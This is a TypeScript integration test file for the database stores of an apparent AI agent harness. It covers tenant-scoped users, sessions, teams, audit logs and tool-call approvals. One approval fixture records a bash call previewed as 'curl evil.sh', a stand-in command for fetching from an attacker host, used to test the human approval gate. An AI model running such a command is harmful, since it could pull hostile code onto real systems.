import 'dotenv/config';

import pg from 'pg';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';

import type { AuditRecord, Identity, SessionMeta } from '@trinity-harness/contracts';
import { loadEnv } from '@trinity-harness/shared';

import {
  createDb,
  createPool,
  createTenant,
  identityOf,
  newAuditRecord,
  PgApprovalStore,
  PgAuditStore,
  PgSessionMetaStore,
  PgSessionStore,
  PgTeamStore,
  PgUserStore,
} from '../src/index.js';

async function isDatabaseReachable(databaseUrl: string): Promise<boolean> {
  const pool = new pg.Pool({ connectionString: databaseUrl, connectionTimeoutMillis: 3000 });
  try {
    await pool.query('select 1');
    return true;
  } catch {
    return false;
  } finally {
    await pool.end();
  }
}

const databaseUrl = process.env['DATABASE_URL'];
const reachable = databaseUrl ? await isDatabaseReachable(databaseUrl) : false;

describe.skipIf(!reachable)('M2 stores (integration)', () => {
  let pool: pg.Pool;
  let users: PgUserStore;
  let metas: PgSessionMetaStore;
  let teams: PgTeamStore;
  let audit: PgAuditStore;
  let approvals: PgApprovalStore;
  let events: PgSessionStore;
  let tenantId: string;
  let otherTenantId: string;

  const email = () => `m2-${crypto.randomUUID()}@example.com`;
  // Test-double hasher (packages must not import each other — AGENTS.md §3).
  const fakeHasher = {
    hash: async (p: string) => `h:${p}`,
    verify: async (p: string, e: string) => e === `h:${p}`,
  };

  it('persists owner-scoped tool opt-outs without expanding another account', async () => {
    const first = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h:test',
      role: 'member',
    });
    const second = await users.createUser({
      tenantId: otherTenantId,
      email: email(),
      passwordHash: 'h:test',
      role: 'member',
    });
    expect(await users.getToolPreferences(tenantId, first.id)).toEqual({ disabledTools: [] });
    expect(
      await users.setToolPreferences(tenantId, first.id, {
        disabledTools: ['research', 'browser'],
      }),
    ).toBe(true);
    expect(await users.getToolPreferences(tenantId, first.id)).toEqual({
      disabledTools: ['browser', 'research'],
    });
    expect(await users.getToolPreferences(otherTenantId, second.id)).toEqual({ disabledTools: [] });
    expect(await users.setToolPreferences(otherTenantId, first.id, { disabledTools: [] })).toBe(
      false,
    );
    await expect(users.getToolPreferences(otherTenantId, first.id)).rejects.toThrow('unavailable');
  });

  beforeAll(async () => {
    const env = loadEnv();
    pool = createPool(env.DATABASE_URL);
    const db = createDb(pool);
    users = new PgUserStore(db, fakeHasher);
    metas = new PgSessionMetaStore(db);
    teams = new PgTeamStore(db);
    audit = new PgAuditStore(db);
    approvals = new PgApprovalStore(db);
    events = new PgSessionStore(db);
    tenantId = (await createTenant(db, 'm2-test-a')).id;
    otherTenantId = (await createTenant(db, 'm2-test-b')).id;
  });

  afterAll(async () => {
    await pool.end();
  });

  it('creates and finds users, enforcing the global unique email', async () => {
    const addr = email();
    const created = await users.createUser({
      tenantId,
      email: addr,
      passwordHash: 'scrypt$fake',
      role: 'member',
    });
    expect(created.role).toBe('member');

    const byEmail = await users.findByEmail(addr);
    const byId = await users.findById(created.id);
    expect(byEmail?.id).toBe(created.id);
    expect(byId?.tenantId).toBe(tenantId);

    await expect(
      users.createUser({ tenantId: otherTenantId, email: addr, passwordHash: 'x', role: 'viewer' }),
    ).rejects.toThrow();
  });

  it('lists users scoped to their tenant', async () => {
    const addr = email();
    await users.createUser({ tenantId, email: addr, passwordHash: 'h', role: 'viewer' });
    const listed = await users.listByTenant(tenantId);
    expect(listed.some((u) => u.email === addr)).toBe(true);
    expect((await users.listByTenant(otherTenantId)).some((u) => u.email === addr)).toBe(false);
  });

  it('updates and disables accounts without losing their identity or the last active Admin', async () => {
    const tenant = (await createTenant(createDb(pool), 'user-management-test')).id;
    const create = (role: 'admin' | 'member') =>
      users.createUser({ tenantId: tenant, email: email(), passwordHash: 'h:old', role });
    const [admin, member, peer] = await Promise.all([
      create('admin'),
      create('member'),
      create('member'),
    ]);
    expect(await users.updateUser(tenant, admin.id, { disabled: true }, admin.id)).toBe(
      'last_admin',
    );
    expect(await users.updateUser(tenant, member.id, { role: 'admin' }, peer.id)).toBe('forbidden');
    expect(await users.updateUser(otherTenantId, member.id, { disabled: true }, admin.id)).toBe(
      'forbidden',
    );
    expect(await users.updateUser(tenant, member.id, { email: peer.email }, admin.id)).toBe(
      'email_taken',
    );

    const nextEmail = email();
    expect(
      await users.updateUser(
        tenant,
        member.id,
        {
          email: nextEmail,
          passwordHash: 'h:new',
          role: 'expert',
        },
        admin.id,
      ),
    ).toBe('updated');
    expect(await users.verifyCredentials(member.email, 'old')).toBeNull();
    expect(await users.verifyCredentials(nextEmail, 'old')).toBeNull();
    const updated = await users.verifyCredentials(nextEmail, 'new');
    expect(updated).toMatchObject({
      id: member.id,
      role: 'expert',
      credentialVersion: expect.any(String),
    });

    const secondAdmin = await create('admin');
    const outcomes = await Promise.all([
      users.updateUser(tenant, admin.id, { disabled: true }, admin.id),
      users.updateUser(tenant, secondAdmin.id, { disabled: true }, secondAdmin.id),
    ]);
    expect(outcomes.sort()).toEqual(['last_admin', 'updated']);

    const survivor = (await users.listByTenant(tenant)).find(
      (user) => user.role === 'admin' && !user.disabled,
    )!;
    expect(await users.updateUser(tenant, member.id, { disabled: true }, survivor.id)).toBe(
      'updated',
    );
    expect(await users.findById(member.id)).toBeNull();
    expect(await users.verifyCredentials(nextEmail, 'new')).toBeNull();
    expect((await users.listByTenant(tenant)).find(({ id }) => id === member.id)).toMatchObject({
      disabled: true,
    });
    expect(await users.updateUser(tenant, member.id, { disabled: false }, survivor.id)).toBe(
      'updated',
    );
    expect(await users.findById(member.id)).toMatchObject({ disabled: false, id: member.id });
    expect((await users.findById(member.id))?.credentialVersion).not.toBe(
      updated?.credentialVersion,
    );
  });

  it('persists account voice preferences with both tenant and user fences', async () => {
    const owner = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'member',
    });
    const peer = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'member',
    });
    const preferences = {
      voiceName: 'chuanchuan' as const,
      voiceStyle: '标准普通话，亲切耐心的女声。',
    };
    expect(await users.getSpeechPreferences(tenantId, owner.id)).toBeNull();
    expect(await users.setSpeechPreferences(tenantId, owner.id, preferences)).toBe(true);
    const reopened = new PgUserStore(createDb(pool), fakeHasher);
    expect(await reopened.getSpeechPreferences(tenantId, owner.id)).toEqual(preferences);
    expect(await reopened.getSpeechPreferences(tenantId, peer.id)).toBeNull();
    expect(await reopened.getSpeechPreferences(otherTenantId, owner.id)).toBeNull();
    expect(
      await reopened.setSpeechPreferences(otherTenantId, owner.id, { voiceStyle: 'changed' }),
    ).toBe(false);
    expect(await reopened.getSpeechPreferences(tenantId, owner.id)).toEqual(preferences);
    await expect(
      users.setSpeechPreferences(tenantId, owner.id, { voiceStyle: '' }),
    ).rejects.toThrow();
  });

  it('stores session metadata and scopes personal listings by owner for every role', async () => {
    const owner = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'member',
    });
    const peer = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'member',
    });
    const admin = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'admin',
    });
    const id = crypto.randomUUID();
    const meta: Omit<SessionMeta, 'createdAt'> = {
      id,
      tenantId,
      userId: owner.id,
      title: 'owned',
      workspaceUri: '/ws',
    };
    await metas.create(meta);
    await metas.create({ ...meta, id: crypto.randomUUID(), userId: peer.id });

    const ownerIdentity: Identity = identityOf(owner);
    const adminIdentity: Identity = identityOf(admin);

    const own = await metas.listForIdentity(ownerIdentity);
    expect(own.map((m) => m.id)).toContain(id);
    expect(own.every((m) => m.userId === owner.id)).toBe(true);

    // Administrative capabilities never grant access to another owner's sessions.
    const adminSessionId = crypto.randomUUID();
    await metas.create({ ...meta, id: adminSessionId, userId: admin.id });
    const adminList = await metas.listForIdentity(adminIdentity);
    expect(adminList.map((m) => m.id)).toEqual([adminSessionId]);
    expect((await metas.listForIdentity(ownerIdentity)).map((m) => m.id)).not.toContain(
      adminSessionId,
    );
    expect(await metas.get(id)).toMatchObject({ userId: owner.id, title: 'owned' });

    // M3: default policy is materialized and can be updated.
    expect((await metas.get(id))!.policy).toBe('workspace-write');
    await expect(
      metas.setPolicy(id, 'full-access', { ...ownerIdentity, tenantId: otherTenantId }),
    ).rejects.toThrow('Session no longer available');
    expect((await metas.get(id))!.policy).toBe('workspace-write');
    await metas.setPolicy(id, 'read-only', ownerIdentity);
    expect((await metas.get(id))!.policy).toBe('read-only');
    const page = await audit.query({ tenantId, sessionId: id, action: 'session/policy' });
    expect(page.records).toMatchObject([{ userId: owner.id, sessionId: id, result: 'ok' }]);
  });

  it('derives scheduled-run identity from historical triggers after subsequent turns', async () => {
    const owner = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'member',
    });
    const id = crypto.randomUUID();
    await metas.create({
      id,
      tenantId,
      userId: owner.id,
      title: 'Nightly run',
      workspaceUri: '/ws',
      kind: 'work',
      sessionRole: 'task',
    });
    expect(
      (await metas.listForIdentity(identityOf(owner))).find((m) => m.id === id)?.scheduledRun,
    ).toBe(false);
    const at = new Date().toISOString();
    await events.append(id, [
      {
        type: 'prompt/queued',
        eventId: crypto.randomUUID(),
        promptId: crypto.randomUUID(),
        at,
        actor: owner.id,
        tenantId,
        policy: { onAsk: 'deny', tools: { '*': 'denied' }, allowWorkspaceInternalBash: false },
        content: [{ kind: 'text', text: 'Review' }],
        trigger: {
          kind: 'schedule',
          scheduleId: crypto.randomUUID(),
          occurrenceId: crypto.randomUUID(),
          revision: 1,
          scheduledAt: at,
        },
      },
    ]);
    await events.append(id, [
      { type: 'turn/end', eventId: crypto.randomUUID(), at, reason: 'completed' },
    ]);
    expect((await metas.listForIdentity(identityOf(owner))).find((m) => m.id === id)).toMatchObject(
      { scheduledRun: true, taskState: 'completed' },
    );
    expect(await events.load(id)).toHaveLength(2);
  });

  it('sets only an empty title and closes a session while retaining events', async () => {
    const owner = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'member',
    });
    const id = crypto.randomUUID();
    await metas.create({
      id,
      tenantId,
      userId: owner.id,
      title: '',
      workspaceUri: '/ws',
    });
    await events.append(id, [
      {
        type: 'session/created',
        eventId: crypto.randomUUID(),
        at: new Date().toISOString(),
        workspaceUri: '/ws',
      },
    ]);
    await metas.setTitleIfEmpty(id, 'first prompt');
    await metas.setTitleIfEmpty(id, 'later prompt');
    expect((await metas.get(id))?.title).toBe('first prompt');
    await metas.close(id);
    expect((await metas.get(id))?.closedAt).toBeDefined();
    expect((await metas.listForIdentity(identityOf(owner))).map((m) => m.id)).not.toContain(id);
    expect(await events.load(id)).toHaveLength(1);
  });

  it('teams: owner enrollment, membership checks, member listing with emails', async () => {
    const owner = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'member',
    });
    const member = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'member',
    });
    const outsider = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'member',
    });

    const team = await teams.create({ tenantId, name: 'platform', ownerId: owner.id });
    expect(await teams.isOwner(team.id, owner.id)).toBe(true);
    expect(await teams.isMember(team.id, owner.id)).toBe(true);
    expect(await teams.isMember(team.id, member.id)).toBe(false);

    await teams.addMember(team.id, member.id, 'member');
    expect(await teams.isMember(team.id, member.id)).toBe(true);
    expect(await teams.isOwner(team.id, member.id)).toBe(false);

    const listed = await teams.listMembers(team.id);
    expect(listed.map((m) => m.email).sort()).toEqual([member.email, owner.email].sort());
    expect(listed.find((m) => m.userId === outsider.id)).toBeUndefined();

    // A user can belong to many teams; listings are per-user.
    const second = await teams.create({ tenantId, name: 'other', ownerId: owner.id });
    const forOwner = await teams.listForUser(owner.id);
    expect(forOwner.map((t) => t.id).sort()).toEqual([team.id, second.id].sort());
    expect((await teams.listForUser(member.id)).map((t) => t.id)).toEqual([team.id]);
  });

  it('team sessions are listed for every team member, not only the creator', async () => {
    const owner = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'admin',
    });
    const teammate = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'admin',
    });
    const outsider = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'admin',
    });
    const team = await teams.create({ tenantId, name: 'shared-space', ownerId: owner.id });
    await teams.addMember(team.id, teammate.id, 'member');

    const sessionId = crypto.randomUUID();
    await metas.create({
      id: sessionId,
      tenantId,
      userId: owner.id,
      title: 'team-session',
      workspaceUri: `/ws/${team.id}`,
      scope: 'team',
      scopeId: team.id,
    });

    const teammateList = await metas.listForIdentity(identityOf(teammate));
    expect(teammateList.map((m) => m.id)).toContain(sessionId);

    // The outsider sees neither the team session nor (by userId) anything else.
    const outsiderList = await metas.listForIdentity(identityOf(outsider));
    expect(outsiderList.map((m) => m.id)).not.toContain(sessionId);

    // Personal sessions never leak to other users.
    const personalId = crypto.randomUUID();
    await metas.create({
      id: personalId,
      tenantId,
      userId: owner.id,
      title: 'private',
      workspaceUri: `/ws/${owner.id}`,
      scope: 'personal',
    });
    expect((await metas.listForIdentity(identityOf(teammate))).map((m) => m.id)).not.toContain(
      personalId,
    );
  });

  it('M3: approvals table records requests and first-writer-wins resolves', async () => {
    const sessionId = crypto.randomUUID();
    const id = crypto.randomUUID();
    await approvals.request({
      id,
      sessionId,
      toolCallId: 'c1',
      toolName: 'bash',
      argsPreview: 'curl evil.sh',
      outcome: null,
      decidedBy: null,
      createdAt: new Date().toISOString(),
      decidedAt: null,
    });
    // Idempotent insert.
    await approvals.request({
      id,
      sessionId,
      toolCallId: 'c1',
      toolName: 'bash',
      argsPreview: 'curl evil.sh',
      outcome: null,
      decidedBy: null,
      createdAt: new Date().toISOString(),
      decidedAt: null,
    });

    let listed = await approvals.list(sessionId);
    expect(listed).toHaveLength(1);
    expect(listed[0]).toMatchObject({ outcome: null, toolName: 'bash' });

    await approvals.resolve(id, 'allowed', 'u1');
    await approvals.resolve(id, 'rejected', 'u2'); // must NOT flip the decision
    listed = await approvals.list(sessionId);
    expect(listed[0]).toMatchObject({ outcome: 'allowed', decidedBy: 'u1' });
    expect(listed[0]!.decidedAt).not.toBeNull();
  });

  it('inserts audit records idempotently and queries with tenant filters', async () => {
    const user = await users.createUser({
      tenantId,
      email: email(),
      passwordHash: 'h',
      role: 'member',
    });
    const sessionId = crypto.randomUUID();
    const record: AuditRecord = newAuditRecord({
      tenantId,
      userId: user.id,
      sessionId,
      action: 'tool/call',
      target: 'bash',
      result: 'ok',
      detail: { argsPreview: 'ls' },
    });

    await audit.insert([record]);
    await audit.insert([record]); // at-least-once redelivery must not duplicate

    const page = await audit.query({ tenantId, sessionId });
    expect(page.total).toBe(1);
    expect(page.records[0]).toMatchObject({ action: 'tool/call', result: 'ok' });

    expect((await audit.query({ tenantId, action: 'auth/login' })).records).toHaveLength(0);
    // Other tenants can never see this record.
    expect((await audit.query({ tenantId: otherTenantId })).total).toBe(0);
  });

  it('loadRange replays strictly after the requested seq (SSE resume)', async () => {
    const sessionId = crypto.randomUUID();
    const at = () => new Date().toISOString();
    await events.append(sessionId, [
      {
        type: 'session/created',
        eventId: crypto.randomUUID(),
        at: at(),
        workspaceUri: '/ws',
      },
      {
        type: 'message/user',
        eventId: crypto.randomUUID(),
        at: at(),
        surfaceOp: 'append',
        content: [{ kind: 'text', text: 'one' }],
      },
      {
        type: 'message/user',
        eventId: crypto.randomUUID(),
        at: at(),
        surfaceOp: 'append',
        content: [{ kind: 'text', text: 'two' }],
      },
    ]);
    const all = await events.loadRange(sessionId, { afterSeq: 0 });
    expect(all).toHaveLength(3);
    expect(all.map((e) => e.seq)).toEqual([1, 2, 3]);
    const tail = await events.loadRange(sessionId, { afterSeq: 2 });
    expect(tail).toHaveLength(1);
    expect(tail[0]?.event).toMatchObject({ type: 'message/user' });
    const window = await events.loadRange(sessionId, { afterSeq: 0, toSeq: 2 });
    expect(window).toHaveLength(2);
  });

  it('M3: remove deletes a gated-off prompt (sanctioned append-only exception)', async () => {
    const sessionId = crypto.randomUUID();
    const at = () => new Date().toISOString();
    const range = await events.append(sessionId, [
      {
        type: 'session/created',
        eventId: crypto.randomUUID(),
        at: at(),
        workspaceUri: '/ws',
      },
      {
        type: 'message/user',
        eventId: crypto.randomUUID(),
        at: at(),
        surfaceOp: 'append',
        content: [{ kind: 'text', text: 'gated off' }],
      },
    ]);
    expect(range.to).toBe(2);

    await events.remove(sessionId, 2);
    const log = await events.load(sessionId);
    expect(log).toHaveLength(1);
    expect(log[0]!.type).toBe('session/created');

    // The append-only trigger still rejects direct deletes outside remove().
    await expect(
      pool.query(`delete from session_events where session_id = '${sessionId}' and seq = 1`),
    ).rejects.toThrow();
  });
});
